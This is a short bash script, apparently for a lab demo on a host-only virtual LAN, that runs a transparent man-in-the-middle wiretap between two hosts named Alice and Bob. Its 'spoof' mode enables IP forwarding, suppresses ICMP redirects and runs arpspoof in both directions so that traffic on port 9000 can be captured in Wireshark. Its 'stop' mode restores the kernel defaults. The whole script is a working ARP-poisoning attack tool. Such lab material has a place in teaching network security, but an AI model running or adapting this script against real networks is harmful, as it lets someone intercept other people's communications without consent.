#!/usr/bin/env bash
# trudy.sh — MeTM transparent wiretap control (arpspoof + kernel forward, no REDIRECT).
#   ./trudy.sh spoof   start ARP poisoning + forwarding (clean eavesdrop; no connection drop)
#   ./trudy.sh stop    stop poisoning, restore kernel defaults, let ARP caches heal
# Interface/IPs match the demo LAN (host-only VMnet1).
IFACE=eth0
ALICE=192.168.136.1
BOB=192.168.136.20

case "$1" in
  spoof)
    echo "[trudy] enabling forwarding, silencing ICMP redirects..."
    sudo sysctl -w net.ipv4.ip_forward=1 >/dev/null
    sudo sysctl -w net.ipv4.conf.all.send_redirects=0 >/dev/null
    sudo sysctl -w net.ipv4.conf.$IFACE.send_redirects=0 >/dev/null
    echo "[trudy] poisoning Alice($ALICE) <-> Bob($BOB) on $IFACE (Ctrl-C to stop)"
    sudo arpspoof -i $IFACE -t $ALICE $BOB >/tmp/arp_a.log 2>&1 &
    sudo arpspoof -i $IFACE -t $BOB $ALICE >/tmp/arp_b.log 2>&1 &
    echo "[trudy] running. Wireshark on $IFACE, filter: tcp.port == 9000"
    wait
    ;;
  stop)
    echo "[trudy] stopping..."
    sudo pkill -x arpspoof 2>/dev/null
    sleep 1
    sudo sysctl -w net.ipv4.ip_forward=0 >/dev/null
    sudo sysctl -w net.ipv4.conf.all.send_redirects=1 >/dev/null
    sudo sysctl -w net.ipv4.conf.$IFACE.send_redirects=1 >/dev/null
    sudo iptables -t nat -F 2>/dev/null
    echo "[trudy] stopped; defaults restored."
    ;;
  *) echo "usage: $0 {spoof|stop}"; exit 1;;
esac
